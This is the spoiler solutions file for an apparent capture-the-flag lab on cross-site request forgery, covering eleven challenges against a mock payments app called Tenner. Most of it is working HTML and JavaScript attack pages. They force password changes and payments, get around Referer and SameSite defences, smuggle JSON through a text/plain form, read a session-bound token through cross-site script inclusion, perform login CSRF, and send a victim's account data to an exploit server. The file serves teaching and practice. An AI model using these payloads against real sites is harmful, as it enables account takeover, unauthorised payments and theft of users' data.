# Solutions · Cross-site request forgery (Tenner)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8130` · Exploit server: `http://localhost:8131`

Every solution is a page stored on the exploit server and sent to one person. `ME` is your own
member name. Most pages are this form with different fields:

```html
<form id="f" method="post" action="http://127.0.0.1:8130/PATH">
  <input type="hidden" name="NAME" value="VALUE">
</form>
<script>document.getElementById('f').submit()</script>
```

| # | Challenge | Send | Defence | Technique | Flag in |
|---|-----------|------|---------|-----------|---------|
| 1 | Old settings page | Noor | none | auto-submitted form | her private note |
| 2 | Trusted contacts | Ravi | none, and it is a GET | a link | his statement |
| 3 | Webhook | Imogen | token, only if present | leave the token out | snapshot sent to your server |
| 4 | Ask to join | Greta | token, anybody's | use your own token | key safe code of the house |
| 5 | A second keeper | Bruno | Referer, only if present | `no-referrer` | deposit reference |
| 6 | Tenner Pay | Dara | `SameSite=Lax` | GET with `_method=POST` | memo of the payment |
| 7 | Send a statement | Lena | Referer must contain the host | host in your URL + `unsafe-url` | your inbox |
| 8 | The API | Tomas | JSON body | `text/plain` form | his statement |
| 9 | Sign in | Felix | none on the login form | login CSRF | payout account on YOUR account |
| 10 | New password form | Signe | correct token | read it from `session.js` | her private note |
| 11 | Operator console | Odile | `SameSite=Strict` | on-site redirect | operator key |

---

## 1 · The old settings page

`POST /legacy/settings/password` with `password=...` and nothing else.

Form: `PATH` = `/legacy/settings/password`, field `password` = a password of yours. Send Noor,
sign in as `noor` with it and open the account page.

## 2 · Trusted contacts

Adding a contact is `GET /contacts/add?user=ME`.

```html
<script>location = 'http://127.0.0.1:8130/contacts/add?user=ME'</script>
```

Send Ravi, then open `/statement/ravi`.

## 3 · Webhook

`POST /account/webhook` checks the `csrf` field when it is in the request. Without the field the
check is skipped. Form: `PATH` = `/account/webhook`, field `url` = `http://localhost:8131/x`, no
`csrf` field. Send Imogen: Tenner posts a snapshot of her account to the exploit server.

## 4 · Ask to join

Press **Ask to join** on 12 Marlowe Road and note your request number `N`. Approval is
`POST /house/1/requests/N/approve` with a `csrf` field that only has to be a token Tenner issued
to somebody. Take yours from `/account/session.js`.

Form: `PATH` = `/house/1/requests/N/approve`, field `csrf` = your token. Send Greta and reload the
house page.

## 5 · A second keeper

`POST /house/2/owner` with `member=ME` compares the Referer with Tenner's address, unless there
is no Referer.

```html
<meta name="referrer" content="no-referrer">
<form id="f" method="post" action="http://127.0.0.1:8130/house/2/owner">
  <input type="hidden" name="member" value="ME">
</form>
<script>document.getElementById('f').submit()</script>
```

Send Bruno. The house page now shows you the deposit reference.

## 6 · Tenner Pay

`/pay` is guarded by `tn_pay`, a `SameSite=Lax` cookie: it does not travel with a POST from
another site. It does travel with a top-level GET, and the Pay router accepts `_method`:

```html
<script>location = 'http://127.0.0.1:8130/pay/send?_method=POST&to=ME&amount=5'</script>
```

Send Dara and open **Pay**: the payment shows her memo.

## 7 · Send a statement

`POST /statement/send` with `to=ME` wants a Referer that contains `127.0.0.1:8130`, anywhere.
Give your page the response header `Referrer-Policy: unsafe-url` (headers box of the exploit
server) so that the whole address is sent, and put the host in the address:

```html
<form id="f" method="post" action="http://127.0.0.1:8130/statement/send">
  <input type="hidden" name="to" value="ME">
</form>
<script>
  history.pushState('', '', '/?127.0.0.1:8130');
  document.getElementById('f').submit();
</script>
```

Send Lena and open your inbox.

## 8 · The API

`POST /api/v1/contacts` reads JSON from the body and ignores the Content-Type.

```html
<form id="f" method="post" enctype="text/plain" action="http://127.0.0.1:8130/api/v1/contacts">
  <input type="hidden" name='{"user":"ME","pad":"' value='"}'>
</form>
<script>document.getElementById('f').submit()</script>
```

The body is `{"user":"ME","pad":"="}`. Send Tomas, then open `/statement/tomas`.

## 9 · Sign in

The login form has no token. Form: `PATH` = `/account/login`, fields `username` = `ME` and
`password` = your password. Send Felix: he is signed in to your account, opens Tenner and saves
his payout account. Read it on your own account page.

## 10 · The new password form

`POST /account/security/password` checks a token that is tied to the session. The page gets that
token from `/account/session.js`, which sets `window.TENNER`. A script can be included from any
site and the `SameSite=None` cookie goes with the request:

```html
<script src="http://127.0.0.1:8130/account/session.js"></script>
<form id="f" method="post" action="http://127.0.0.1:8130/account/security/password">
  <input type="hidden" name="csrf" id="t">
  <input type="hidden" name="password" value="chosen-by-me">
</form>
<script>
  document.getElementById('t').value = window.TENNER.csrf;
  document.getElementById('f').submit();
</script>
```

Send Signe, sign in as `signe` and read her private note.

## 11 · The operator console

`robots.txt` names `/admin`, and `/assets/admin.js` shows how roles are changed:
`/admin/members/role?member=NAME&role=staff`. The console is guarded by `tn_admin`, a
`SameSite=Strict` cookie, so a link from your page arrives without it.

Tenner's own `/done?back=...` slip sends the visitor to the path in `back` with a script. That
second request starts on Tenner, and the Strict cookie goes with it:

```html
<script>
  location = 'http://127.0.0.1:8130/done?back=' +
             encodeURIComponent('/admin/members/role?member=ME&role=staff');
</script>
```

Send Odile, then open `/admin`.
